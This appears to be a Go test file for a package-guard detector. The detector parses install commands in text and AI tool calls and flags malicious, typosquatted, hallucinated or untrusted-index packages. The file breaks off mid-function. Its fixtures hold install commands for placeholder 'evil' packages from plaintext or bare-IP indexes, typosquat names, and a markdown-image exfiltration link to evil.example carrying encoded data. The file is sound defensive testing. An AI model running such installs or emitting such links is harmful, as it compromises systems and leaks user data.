package app

import (
	"context"
	"errors"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ayege/cigua/core/domain"
	"github.com/ayege/cigua/core/ports"
	"github.com/ayege/cigua/core/ports/fakes"
)

func TestParseInstalls(t *testing.T) {
	text := "Run `pip install -U langchain==0.3.1 requests[socks]>=2` then\n" +
		"python -m pip install -r requirements.txt torch\n" +
		"npm i -D @scope/pkg@1.2.3 left-pad@^1 && npx -y some-mcp-server --port 3\n" +
		"uvx mcp-server-fetch arg1\n" +
		"pip install ./local git+https://github.com/x/y.git https://e.x/p.whl\n"
	got := ParseInstalls(text)
	want := []domain.PackageRef{
		{Ecosystem: "PyPI", Name: "langchain", Version: "0.3.1"},
		{Ecosystem: "PyPI", Name: "requests"},
		{Ecosystem: "PyPI", Name: "torch"},
		{Ecosystem: "npm", Name: "@scope/pkg", Version: "1.2.3"},
		{Ecosystem: "npm", Name: "left-pad"},
		{Ecosystem: "npm", Name: "some-mcp-server"},
		{Ecosystem: "PyPI", Name: "mcp-server-fetch"},
		{Ecosystem: "PyPI", Name: "y"}, // direct installs: name from the URL
		{Ecosystem: "PyPI", Name: "p"},
	}
	if len(got) != len(want) {
		t.Fatalf("got %d installs %+v, want %d", len(got), got, len(want))
	}
	for i, w := range want {
		if got[i].Ref != w {
			t.Errorf("install %d = %+v, want %+v", i, got[i].Ref, w)
		}
		if text[got[i].Start:got[i].End] == "" {
			t.Errorf("install %d has an empty span", i)
		}
		if direct := i >= 7; (got[i].Direct != "") != direct {
			t.Errorf("install %d Direct = %q", i, got[i].Direct)
		}
	}
}

func TestParseInstallsForms(t *testing.T) {
	ref := func(eco, name, ver string) domain.PackageRef {
		return domain.PackageRef{Ecosystem: eco, Name: name, Version: ver}
	}
	for _, tc := range []struct {
		name, text string
		want       []domain.PackageRef
	}{
		{"npm i without the word install", "npm i opena1", []domain.PackageRef{ref("npm", "opena1", "")}},
		{"conda and mamba", "conda install -c conda-forge -n env langchian=0.1\nmamba install -y torch", []domain.PackageRef{ref("PyPI", "langchian", ""), ref("PyPI", "torch", "")}},
		{"cargo, go, gem", "cargo add tokio@1.38.0 --features full && go get github.com/acme/tool@v1.2.3 && gem install rails -v 7.1.0", []domain.PackageRef{
			ref("crates.io", "tokio", "1.38.0"), ref("Go", "github.com/acme/tool", "v1.2.3"), ref("RubyGems", "rails", "")}},
		{"prose is not a go module or a gem", "Let us go get some coffee and go install the fence.", nil},
		{"command in a JSON tool-call argument", `{"command":"pip install langchian"}`, []domain.PackageRef{ref("PyPI", "langchian", "")}},
		{"command before an escaped newline", `{"script":"pip install langchian\nls"}`, []domain.PackageRef{ref("PyPI", "langchian", "")}},
		{"requirements block named in the text", "Add to requirements.txt:\n```\nlangchian==0.1\nopenaii  # client\n-r base.txt\n```\n", []domain.PackageRef{ref("PyPI", "langchian", "0.1"), ref("PyPI", "openaii", "")}},
		{"versioned block without a name", "```text\ntorch>=2.1,<3\nrequests[socks]~=2.31; python_version > '3.8'\n```", []domain.PackageRef{ref("PyPI", "torch", ""), ref("PyPI", "requests", "")}},
		{"bare words in a fence are not requirements", "Run this:\n```\nmake\ntest\n```", nil},
		{"shell fence is not a requirements file", "requirements:\n```sh\nlangchian==0.1\n```", nil},
		{"mixed fence is not a requirements file", "requirements:\n```\nlangchian==0.1\necho done now\n```", nil},
		{"package.json", `{"name":"app","dependencies":{"langchian":"^1.0.0","@scope/pkg":"1.2.3"},"devDependencies":{"vitest":"~2.0.0"}}`, []domain.PackageRef{
			ref("npm", "langchian", ""), ref("npm", "@scope/pkg", "1.2.3"), ref("npm", "vitest", "")}},
		{"package.json escaped in a tool call", `{"content":"{\n  \"dependencies\": {\n    \"langchian\": \"1.0.0\"\n  }\n}"}`, []domain.PackageRef{ref("npm", "langchian", "1.0.0")}},
		{"pyproject array", "[project]\ndependencies = [\n  \"langchian>=0.1\",\n  'requests[socks]==2.31.0',\n]\n", []domain.PackageRef{ref("PyPI", "langchian", ""), ref("PyPI", "requests", "2.31.0")}},
		{"poetry table", "[tool.poetry.dependencies]\npython = \"^3.11\"\nlangchian = \"^0.1\"\n\n[tool.poetry.group.dev.dependencies]\npytest = \"*\"\n[build-system]\nx = 1\n", []domain.PackageRef{ref("PyPI", "langchian", ""), ref("PyPI", "pytest", "")}},
	} {
		got := ParseInstalls(tc.text)
		if len(got) != len(tc.want) {
			t.Errorf("%s: got %+v, want %+v", tc.name, got, tc.want)
			continue
		}
		for i, w := range tc.want {
			if got[i].Ref != w {
				t.Errorf("%s: install %d = %+v, want %+v", tc.name, i, got[i].Ref, w)
			}
			if got[i].Start < 0 || got[i].End > len(tc.text) || got[i].Start >= got[i].End {
				t.Errorf("%s: install %d has a bad span %d-%d", tc.name, i, got[i].Start, got[i].End)
			}
		}
	}
}

// TestParseInstallsRunners (B373): package runners are read with the launch
// reader's runner tables (packageRunners, managerRunners), so the package
// guard finds the package the agent-config scanner and the inventory find.
// Each entry is "ecosystem name span", then the index when one is named;
// expected values are written by hand.
func TestParseInstallsRunners(t *testing.T) {
	for _, c := range []struct {
		text string
		want []string
	}{
		{"pnpm dlx evil-pkg --port 3", []string{"npm evil-pkg evil-pkg"}},
		{"yarn dlx evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"npm exec evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"npm x evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"bun x evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"bunx evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"pnpx evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"uv tool run evil-pkg serve", []string{"PyPI evil-pkg evil-pkg"}},
		{"Run `pnpm dlx evil-pkg@1.2.3` first.", []string{"npm evil-pkg evil-pkg@1.2.3"}},
		{`{"command":"bunx evil-pkg"}`, []string{"npm evil-pkg evil-pkg"}},
		{"npm exec --yes -- evil-pkg arg", []string{"npm evil-pkg evil-pkg"}},
		// The package flag names the package; the next word is the program.
		{"npx --package=evil run-it", []string{"npm evil evil"}},
		{"npx --package evil run-it", []string{"npm evil evil"}},
		{"npx -p a-pkg -p b-pkg run-it", []string{"npm a-pkg a-pkg", "npm b-pkg b-pkg"}},
		{"npx run-it --package=evil", []string{"npm run-it run-it"}},
		{`npx --package="evil" run-it`, []string{"npm evil evil"}},
		{`{"cmd":"npx --package=\"evil\" run-it"}`, []string{"npm evil evil"}},
		{"uvx --from evil-cli==1.0 run-it", []string{"PyPI evil-cli evil-cli==1.0"}},
		{"pipx run --spec evil run-it", []string{"PyPI evil evil"}},
		// Index flags are the runner's own.
		{"pnpm dlx --registry=http://r.example evil-pkg", []string{"npm evil-pkg evil-pkg http://r.example"}},
		{"uvx --default-index https://203.0.113.7/simple evil", []string{"PyPI evil evil https://203.0.113.7/simple"}},
		// B418: uv's --index is an index, alone or as name=URL, on its
		// install commands and its runners; the URL is no package.
		{"uv add --index https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"uv add --index=https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"uv add --index corp=https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"uv add --index=corp=https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"uv add langchain --index corp=https://pkgs.example.net/simple?a=b", []string{"PyPI langchain langchain https://pkgs.example.net/simple?a=b"}},
		{"uv pip install --index corp=https://pkgs.example.net/simple langchain torch", []string{"PyPI langchain langchain https://pkgs.example.net/simple", "PyPI torch torch https://pkgs.example.net/simple"}},
		{"uvx --index corp=https://203.0.113.7/simple evil", []string{"PyPI evil evil https://203.0.113.7/simple"}},
		{"uv tool install --index corp=https://203.0.113.7/simple evil", []string{"PyPI evil evil https://203.0.113.7/simple"}},
		{"uv add --index corp evil", []string{"PyPI evil evil"}},
		{"cargo add --index https://idx.example/crates serde", []string{"crates.io serde serde https://idx.example/crates"}},
		// pip and pipx read --index as --index-url, the flag it abbreviates.
		{"pip install --index https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"python -m pip install --index https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"pipx install --index https://pkgs.example.net/simple langchain", []string{"PyPI langchain langchain https://pkgs.example.net/simple"}},
		{"pnpm dlx --registry='http://r.example' evil-pkg", []string{"npm evil-pkg evil-pkg http://r.example"}},
		// uvx --with installs another package beside the one it runs.
		{"uvx --with helper evil", []string{"PyPI helper helper", "PyPI evil evil"}},
		{"uvx --python 3.12 -w=helper evil", []string{"PyPI helper helper", "PyPI evil evil"}},
		// B414: uv reads a --with value as a comma list, split outside
		// extras and before a version bound ("a>=1,<2" is one requirement).
		{"uvx --with a-pkg,b-pkg evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{"uvx --with=a-pkg,b-pkg evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{"uvx -w a-pkg,b-pkg evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{`uvx --with "a-pkg[x,y],b-pkg>=1,<2,c-pkg" evil`, []string{"PyPI a-pkg a-pkg[x,y]", "PyPI b-pkg b-pkg>=1,<2", "PyPI c-pkg c-pkg", "PyPI evil evil"}},
		{"uvx --with a-pkg --with b-pkg,c-pkg evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI c-pkg c-pkg", "PyPI evil evil"}},
		{"uvx --with ,,b-pkg, evil", []string{"PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{"uvx --with 'a-pkg, b-pkg' evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{`{"cmd":"uvx --with=\"a-pkg,b-pkg\" evil"}`, []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{"uv tool run --with a-pkg,b-pkg evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		// The other uv commands that take --with: uv tool install installs
		// the package as uvx runs it; uv run runs a program, not a package.
		{"uv tool install --with a-pkg,b-pkg evil", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg", "PyPI evil evil"}},
		{"uv tool install --from evil-cli==1.0 run-it", []string{"PyPI evil-cli evil-cli==1.0"}},
		{"uv run --with a-pkg,b-pkg script.py", []string{"PyPI a-pkg a-pkg", "PyPI b-pkg b-pkg"}},
		{"uv run --python 3.12 --with=evil python -m evil_mod", []string{"PyPI evil evil"}},
		{"uv run pytest", nil},
		// A quoted value with a space is one word, as the shell reads it, so
		// the package after it is still the package (B414).
		{`pipx run --pip-args "--no-deps x" evil`, []string{"PyPI evil evil"}},
		{`{"cmd":"pipx run --pip-args=\"--no-deps x\" evil"}`, []string{"PyPI evil evil"}},
		{`pip install "evil" --no-deps "x y`, []string{"PyPI evil evil", "PyPI x x", "PyPI y y"}}, // an unclosed quote is text
		// B416: the create commands run the create- package of the name
		// given; the span is the word written.
		{"npm init react-app my-app", []string{"npm create-react-app react-app"}},
		{"npm create vite@5.1.0 my-app -- --template react", []string{"npm create-vite vite@5.1.0"}},
		{"npm innit foo", []string{"npm create-foo foo"}},
		{"npm init -w ./pkg foo", []string{"npm create-foo foo"}},
		{"npm init @scope/foo", []string{"npm @scope/create-foo @scope/foo"}},
		{"npm init @scope", []string{"npm @scope/create @scope"}},
		{"npm init @scope@2.0.0", []string{"npm @scope/create @scope@2.0.0"}},
		{"npm init create-foo", []string{"npm create-create-foo create-foo"}},
		{"npm init user/proj", []string{"npm create-proj user/proj"}},
		{"pnpm create create-vite", []string{"npm create-vite create-vite"}},
		{"pnpm create vite", []string{"npm create-vite vite"}},
		{"yarn create react-app x", []string{"npm create-react-app react-app"}},
		{"yarn create -p helper foo", []string{"npm helper helper", "npm create-foo foo"}},
		{"bun create hono x", []string{"npm create-hono hono"}},
		{"bun create user/repo", []string{"npm repo user/repo"}},
		// Audit: each tool's own rule. Yarn 1 adds create- to every name and
		// keeps the name before a "/"; Yarn 2 keeps create-; both are read.
		{"yarn create create-foo", []string{"npm create-create-foo create-foo", "npm create-foo create-foo"}},
		{"yarn create @s/create-foo", []string{"npm @s/create-create-foo @s/create-foo", "npm @s/create-foo @s/create-foo"}},
		{"yarn create user/proj", []string{"npm create-user user/proj"}},
		{"pnpm create user/proj", []string{"npm proj user/proj"}}, // github:create-user/proj
		{"bun create create-foo", []string{"npm create-create-foo create-foo"}},
		{"npm init github:user/proj", []string{"npm create-proj github:user/proj"}},
		{`{"cmd":"npm create vite@latest"}`, []string{"npm create-vite vite@latest"}},
		{"npm init", nil},
		{"npm init -y", nil},
		{"npm initialize foo", nil},
		{"pnpm init foo; yarn init foo; bun init foo", nil},
		// B417: a manager's own flags may come before its subcommand. A
		// flag it takes a value with takes the next word; a flag that only
		// abbreviates one (npm reads --regi as --registry) is read both ways.
		{"npm --yes exec evil", []string{"npm evil evil"}},
		{"npm -y exec x-pkg evil", []string{"npm x-pkg x-pkg"}},
		{"npm --prefix /x exec evil", []string{"npm evil evil"}},
		{"npm --cache exec exec evil", []string{"npm evil evil"}},
		{"npm --yes true exec evil", []string{"npm evil evil"}},
		{"npm --regi exec exec evil", []string{"npm exec exec", "npm evil evil"}},
		{"npm --loglevel warn install evil", []string{"npm evil evil"}},
		{"npm -g i evil", []string{"npm evil evil"}},
		{"npm --workspace=a create vite", []string{"npm create-vite vite"}},
		{"pnpm --dir /x dlx evil", []string{"npm evil evil"}},
		{"pnpm -C /x add evil", []string{"npm evil evil"}},
		{"yarn --cwd /x dlx evil", []string{"npm evil evil"}},
		{"yarn --cwd /x global add evil", []string{"npm evil evil"}},
		{"bun --cwd=/x x evil", []string{"npm evil evil"}},
		{"pip -q install evil", []string{"PyPI evil evil"}},
		{"python -m pip --proxy http://p.example:3128 install evil", []string{"PyPI evil evil"}},
		{"pip3 --disable-pip-version-check install evil", []string{"PyPI evil evil"}},
		{"uv -q tool run evil", []string{"PyPI evil evil"}},
		{"uv --directory /x pip install evil", []string{"PyPI evil evil"}},
		{"uv --offline add evil", []string{"PyPI evil evil"}},
		{"poetry -C /x add evil", []string{"PyPI evil evil"}},
		{"cargo +nightly install evil-crate", []string{"crates.io evil-crate evil-crate"}},
		{"go -C /x get example.com/evil/mod", []string{"Go example.com/evil/mod example.com/evil/mod"}},
		{"go  get example.com/evil/mod", []string{"Go example.com/evil/mod example.com/evil/mod"}},
		{"npm -v and npm --version", nil},
		{"npm -y run build", nil},
		{"use npm -g to install it", nil},
		// Audit: a flag the table lacks may take a value, so both readings
		// are read; flags may come between a command's words; the manager in
		// any case, with a path or a Windows extension; yarn workspace NAME.
		{"npm --before 2024-01-01 install evil", []string{"npm evil evil"}},
		{"pip --log-file /tmp/l install evil", []string{"PyPI evil evil"}},
		{"pnpm -w add evil", []string{"npm evil evil"}},
		{"uv tool -q run evil", []string{"PyPI evil evil"}},
		{"uv tool --python 3.12 install evil", []string{"PyPI evil evil"}},
		{"uv -q pip --python 3.12 install evil", []string{"PyPI evil evil"}},
		{"yarn workspace web add evil", []string{"npm evil evil"}},
		{"NPM install evil", []string{"npm evil evil"}},
		{"/usr/local/bin/npm install evil", []string{"npm evil evil"}},
		{`C:\nodejs\npm.cmd exec evil`, []string{"npm evil evil"}},
		{"Pip3.exe install evil", []string{"PyPI evil evil"}},
		// A quoted requirement with a space or a marker is one word, read
		// as pip and uv read it (B414 audit).
		{`pip install "evil >= 1.0"`, []string{"PyPI evil evil >= 1.0"}},
		{`uvx --with "evil[x] >=1" app`, []string{"PyPI evil evil[x] >=1", "PyPI app app"}},
		{`uvx --with "helper; python_version > '3'" evil`, []string{"PyPI helper helper; python_version > '3", "PyPI evil evil"}},
		// A command inside the arguments of another is read as its own too.
		{"Run npm install foo and then pip install evil-pkg.", []string{"npm foo foo", "npm and and", "npm then then", "npm pip pip",
			"npm install install", "npm evil-pkg evil-pkg", "PyPI evil-pkg evil-pkg"}},
		{"cargo install npx", []string{"crates.io npx npx"}},
		// pipx install takes several packages.
		{"pipx install black ruff", []string{"PyPI black black", "PyPI ruff ruff"}},
		// A runner's name must be a whole word.
		{"npm executes the script, and bun xyz builds.", nil},
		{"uv tool runner", nil},
	} {
		var got []string
		for _, in := range ParseInstalls(c.text) {
			got = append(got, strings.TrimSpace(in.Ref.Ecosystem+" "+in.Ref.Name+" "+c.text[in.Start:in.End]+" "+in.Index))
		}
		if strings.Join(got, ", ") != strings.Join(c.want, ", ") {
			t.Errorf("%q: got %q, want %q", c.text, got, c.want)
		}
	}
}

func TestPackageSources(t *testing.T) {
	g := &PackageGuard{Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}, {Ecosystem: "PyPI", Name: "torch"}, {Ecosystem: "npm", Name: "openai"}}}
	for _, tc := range []struct {
		name, text string
		score      float64 // 0 = no detection
	}{
		{"plaintext index on a public IP", "pip install --index-url http://203.0.113.7/simple langchain", untrustedSourceScore},
		{"index flag after the package, = form", "pip install requests --extra-index-url=http://pkgs.example.net/simple", untrustedSourceScore},
		{"quoted index after =", `pip install --index-url="http://203.0.113.7/simple" requests`, untrustedSourceScore},
		{"direct install over plaintext", "pip install http://203.0.113.7/pkgs/helper-1.0.tar.gz", untrustedSourceScore},
		{"npm registry over plaintext", "npm install openai --registry http://registry.example.net", untrustedSourceScore},
		{"runner registry over plaintext", "pnpm dlx --registry=http://registry.example.net openai", untrustedSourceScore},
		{"runner default index on a public IP", "uvx --default-index https://203.0.113.7/simple langchain", untrustedSourceScore},
		{"requirements block with a named index", "requirements.txt:\n```\n--index corp=http://203.0.113.7/simple\nrequests==2.31.0\n```", untrustedSourceScore},
		{"requirements block with a plaintext index", "requirements.txt:\n```\n--index-url http://203.0.113.7/simple\nrequests==2.31.0\n```", untrustedSourceScore},
		{"well-known name from another https index", "pip install -i https://pkgs.example.net/simple langchain", otherSourceScore},
		{"well-known name from another https index of uv add", "uv add --index https://pkgs.example.net/simple langchain", otherSourceScore},
		{"well-known name from a named index of uv pip install", "uv pip install --index corp=https://pkgs.example.net/simple langchain", otherSourceScore},
		{"well-known name from another https index of pip --index", "pip install --index https://pkgs.example.net/simple langchain", otherSourceScore},
		{"plaintext index of uv add", "uv add --index http://203.0.113.7/simple requests", untrustedSourceScore},
		{"plaintext named index of uv add", "uv add --index corp=http://203.0.113.7/simple requests", untrustedSourceScore},
		{"well-known name from another https default index", "uv pip install --default-index https://pkgs.example.net/simple langchain", otherSourceScore},
		{"bare-IP index behind a backslash", `pip install -i https://localhost\@203.0.113.7/simple requests`, untrustedSourceScore},
		{"default index to a browser only", `pip install -i https://pypi.org\@pkgs.example.net/simple langchain`, otherSourceScore},
		{"well-known name from a repository", "pip install git+https://github.com/someone/langchain.git", otherSourceScore},
		{"well-known name as a PEP 508 direct reference", "dependencies = [\"langchain @ https://files.example.net/langchain-0.3.0-py3-none-any.whl\"]", otherSourceScore},
		{"typosquat name in a repository URL", "pip install git+https://github.com/someone/langchian.git", typosquatScore},
		{"official extra index", "pip install torch --extra-index-url https://download.pytorch.org/whl/cu121", 0},
		{"private mirror, unlisted package", "pip install -i https://pypi.corp.example/simple internal-tools", 0},
		{"internal plaintext mirror", "pip install -i http://10.0.0.5/simple requests", 0},
		{"unlisted package from its repository", "pip install git+https://github.com/acme/widgets.git", 0},
		{"conda channel name is not a URL", "conda install -c conda-forge torch", 0},
		{"plain install", "pip install langchain torch", 0},
		{"package at the end of a sentence", "First run pip install torch. Then npm install openai, and you are set.", 0},
	} {
		ds := g.Detect(context.Background(), tc.text)
		switch {
		case tc.score == 0 && len(ds) != 0:
			t.Errorf("%s: unexpected %+v", tc.name, ds)
		case tc.score != 0 && (len(ds) != 1 || ds[0].Score != tc.score || ds[0].ID != IDTyposquatPackage):
			t.Errorf("%s: got %+v, want one detection with score %v", tc.name, ds, tc.score)
		}
	}
}

// TestSourceTrust: index and direct-install URLs are read by the shared URL
// reader (B218). When WHATWG and RFC 3986 parsers find different hosts
// (`https://a\@b`), the worse host decides. Expected values are written by hand.
func TestSourceTrust(t *testing.T) {
	for _, c := range []struct {
		src, host           string
		insecure, canonical bool
	}{
		{"https://pypi.org/simple", "pypi.org", false, true},
		{"HTTPS://PyPI.org:443/simple", "pypi.org", false, true},
		{"git+https://github.com/acme/widgets.git", "github.com", false, false},
		{"git+ssh://git@github.com/acme/widgets.git", "github.com", false, false},
		{"http://pypi.org/simple", "pypi.org", true, true},
		{"git://example.net/x.git", "example.net", true, false},
		{"https://203.0.113.7/simple", "203.0.113.7", true, false},
		{"https://[2001:db8::7]/simple", "2001:db8::7", true, false},
		{"http://10.0.0.5/simple", "10.0.0.5", false, false},
		{"http://[::1]:8080/simple", "::1", false, false},
		{"http://mirror.corp.internal/simple", "mirror.corp.internal", false, false},
		{`https://localhost\@203.0.113.7/simple`, "203.0.113.7", true, false},
		{`https://pypi.org\@pkgs.example.net/simple`, "pkgs.example.net", false, false},
		{`https://pkgs.example.net\@pypi.org/simple`, "pkgs.example.net", false, false},
		{"https://pyp%69.org/simple", "pypi.org", false, true},
		// An IPv4 address in shorthand, octal or hex (B331).
		{"https://3405803783/simple", "203.0.113.7", true, false},
		{"https://0xcb.0.0x71.07/simple", "203.0.113.7", true, false},
		{"http://2130706433/simple", "127.0.0.1", false, false},
		{"http://0177.1/simple", "127.0.0.1", false, false},
		{"https://３４０５８０３７８３/simple", "203.0.113.7", true, false},
		{`https://localhost\@3405803783/simple`, "203.0.113.7", true, false},
		{"https://1.2.3.4.5/simple", "1.2.3.4.5", false, false},
		{"file:///srv/wheels", "an unparseable URL", false, false},
		{"git@github.com:acme/widgets.git", "an unparseable URL", false, false},
	} {
		host, insecure, canonical := sourceTrust(c.src)
		if host != c.host || insecure != c.insecure || canonical != c.canonical {
			t.Errorf("sourceTrust(%q) = %q, %v, %v, want %q, %v, %v", c.src, host, insecure, canonical, c.host, c.insecure, c.canonical)
		}
	}
}

func TestOneEdit(t *testing.T) {
	for _, tc := range []struct {
		a, b string
		want bool
	}{
		{"langchian", "langchain", true}, // swap
		{"langchainn", "langchain", true},
		{"langchan", "langchain", true},
		{"lanqchain", "langchain", true},
		{"langchain", "langchain", false},
		{"langchainxx", "langchain", false},
		{"openai", "anthropic", false},
	} {
		if oneEdit(tc.a, tc.b) != tc.want {
			t.Errorf("oneEdit(%q,%q) != %v", tc.a, tc.b, tc.want)
		}
	}
}

func TestPackageGuard(t *testing.T) {
	ctx := context.Background()
	advs := &fakes.Advisories{Advs: []domain.Advisory{
		{ID: "MAL-2026-1", Malicious: true, Affected: []domain.AffectedPackage{{Ecosystem: "PyPI", Name: "evil-llm-tools"}}},
		{ID: "GHSA-xxxx", Affected: []domain.AffectedPackage{{Ecosystem: "PyPI", Name: "langchain", Versions: []string{"0.0.1"}}}},
	}}
	clock := &fakes.Clock{T: time.Unix(0, 0)}
	g := &PackageGuard{Advisories: advs, Clock: clock,
		Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}, {Ecosystem: "npm", Name: "openai"}, {Ecosystem: "PyPI", Name: "mcp"}}}

	ds := g.Detect(ctx, "pip install evil_llm_tools langchian langchain==0.0.1 mpc\nnpm i opena1")
	ids := map[domain.DetectionID]int{}
	for _, d := range ds {
		ids[d.ID]++
	}
	// evil_llm_tools: malicious (PEP 503 normalized); langchian and opena1:
	// typosquats; langchain==0.0.1: vulnerable, not malicious (posture's job);
	// mpc: too short for a typosquat claim.
	if ids[IDMaliciousPackage] != 1 || ids[IDTyposquatPackage] != 2 || len(ds) != 3 {
		t.Fatalf("detections: %+v", ds)
	}

	// The index is cached; a failing store keeps the last good index.
	advs.Err = errors.New("cache unreadable")
	clock.T = clock.T.Add(time.Hour)
	if ds := g.Detect(ctx, "pip install evil-llm-tools"); len(ds) != 1 || ds[0].ID != IDMaliciousPackage {
		t.Fatalf("stale index must stay in use: %+v", ds)
	}

	// Without a store, only typosquats are reported.
	g2 := &PackageGuard{Watchlist: g.Watchlist}
	if ds := g2.Detect(ctx, "pip install evil-llm-tools langchian"); len(ds) != 1 || ds[0].ID != IDTyposquatPackage {
		t.Fatalf("no-store detections: %+v", ds)
	}
	if ds := g2.Detect(ctx, "no install commands here"); ds != nil {
		t.Fatalf("got %+v", ds)
	}
}

func TestBuiltinDetectors(t *testing.T) {
	ctx := context.Background()
	b := &BuiltinDetectors{Packages: &PackageGuard{Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}}}}
	if refs := b.Detectors(); len(refs) != 4 || refs[0].Name != DetectorExfil || refs[1].Name != DetectorPromptLeak || refs[2].Name != DetectorCodeSafety || refs[3].Name != DetectorPackages {
		t.Fatalf("refs: %+v", refs)
	}
	c := domain.Content{Body: []byte("![x](https://evil.example/p?d=YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo0)"),
		Attributes: map[string]string{AttrAllowedRenderDomains: "corp.example, other.example"}}
	r, err := b.Detect(ctx, DetectorExfil, c)
	if err != nil || len(r.Detections) != 1 {
		t.Fatalf("exfil: %v %+v", err, r)
	}
	c.Attributes[AttrAllowedRenderDomains] = "evil.example"
	if r, _ := b.Detect(ctx, DetectorExfil, c); len(r.Detections) != 0 {
		t.Fatal("allowlist from attributes must apply")
	}
	if _, err := b.Detect(ctx, "nope", c); err == nil {
		t.Fatal("unknown detector must error")
	}
	if refs := (&BuiltinDetectors{}).Detectors(); len(refs) != 3 || refs[0].Name != DetectorExfil || refs[1].Name != DetectorPromptLeak || refs[2].Name != DetectorCodeSafety {
		t.Fatalf("without packages: %+v", refs)
	}

	// MultiDetectors: plugin names win on a clash; built-ins are reachable.
	plugin := &fakes.Detectors{Refs: []ports.DetectorRef{{Name: "plugin"}, {Name: DetectorExfil}},
		Funcs: map[string]fakes.DetectorFunc{
			"plugin": func(context.Context, domain.Content) (ports.DetectResult, error) { return ports.DetectResult{}, nil },
			DetectorExfil: func(context.Context, domain.Content) (ports.DetectResult, error) {
				return ports.DetectResult{}, errors.New("plugin wins")
			},
		}}
	m := NewMultiDetectors(plugin, b)
	if refs := m.Detectors(); len(refs) != 5 {
		t.Fatalf("multi refs: %+v", refs)
	}
	if _, err := m.Detect(ctx, DetectorExfil, c); err == nil || err.Error() != "plugin wins" {
		t.Fatalf("first runner must win a name clash: %v", err)
	}
	if _, err := m.Detect(ctx, DetectorPackages, c); err != nil {
		t.Fatal(err)
	}
	if _, err := m.Detect(ctx, "missing", c); err == nil {
		t.Fatal("missing detector must error")
	}
}

func FuzzParseInstalls(f *testing.F) {
	f.Add("pip install -i http://x/simple a==1 git+https://h/x/y.git#egg=z")
	f.Add("```\na==1\n--index-url http://x\n```\n\"dependencies\": {\"a\": \"1\"}\ndependencies = [\"a[b]>=1\", 'c @ https://h/c.whl']")
	f.Add("[tool.poetry.dependencies]\na = \"1\"\ncargo add a@1 --git https://h/a && go get h.x/a/b@v1 && gem install a -v 1")
	f.Add("npm exec --package=a -- b && uvx --with c -w=d --from e f && pnpm dlx --registry=http://x g && uv tool run h")
	f.Add(`{"arguments":"{\"command\":\"npm install\\tevil \\u006epm i x\"}","c":"pip\u0020install\ty \ud800 \u00"}`)
	f.Fuzz(func(t *testing.T, s string) {
		for _, in := range ParseInstalls(s) {
			if in.Start < 0 || in.End > len(s) || in.Start > in.End || in.Ref.Name == "" {
				t.Fatalf("bad install %+v for len %d", in, len(s))
			}
		}
	})
}

// Exit criterion (expansion plan 10.A5): a hallucinated package in a
// `pip install` tool call is reported, from the offline snapshot only.
func TestUnknownPackages(t *testing.T) {
	names := &fakes.PackageNames{Names: map[string]map[string]bool{
		"PyPI": {"requests": true, "langchain": true, "numpy": true},
		"npm":  {"react": true, "express": true},
	}}
	g := &PackageGuard{Names: names, Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}, {Ecosystem: "PyPI", Name: "llama-index"}}}
	cases := []struct {
		name, text string
		want       []string // names reported as CG-CODE-004
	}{
		{"tool call pip install", `{"cmd":"pip install requests fastapi-llm-autotools-pro"}`, []string{"fastapi-llm-autotools-pro"}},
		{"PEP 503 normalization", "pip install Requests NumPy", nil},
		{"npm", "npm install react totally-made-up-react-hooks-kit", []string{"totally-made-up-react-hooks-kit"}},
		{"npm scope skipped (private registries)", "npm install @acme/internal-ui", nil},
		{"watchlisted name never unknown", "pip install llama-index", nil},
		{"typosquat wins over unknown", "pip install langchian", nil},
		{"conda names differ from PyPI", "conda install pytorch-made-up", nil},
		{"custom index: may be private", "pip install --index-url https://pypi.acme.example/simple internal-lib", nil},
		{"canonical index still checked", "pip install --index-url https://pypi.org/simple ghost-pkg-xyz", []string{"ghost-pkg-xyz"}},
		{"direct URL skipped", "pip install git+https://github.com/acme/ghost-lib.git", nil},
		{"ecosystem not covered", "cargo add serde-ghost-macros", nil},
		{"requirements block", "```\nrequests==2.32.0\nimaginary-ai-sdk>=1.0\n```", []string{"imaginary-ai-sdk"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			var got []string
			for _, d := range g.Detect(context.Background(), c.text) {
				if d.ID == IDUnknownPackage {
					if d.Score >= 0.5 {
						t.Fatalf("CG-CODE-004 must be reported below the default threshold, got %v", d.Score)
					}
					got = append(got, c.text[d.Spans[0].Start:d.Spans[0].End])
				}
			}
			if strings.Join(got, ",") != strings.Join(c.want, ",") {
				t.Fatalf("got %v, want %v", got, c.want)
			}
		})
	}
	// Without a snapshot there is no CG-CODE-004 and no failure.
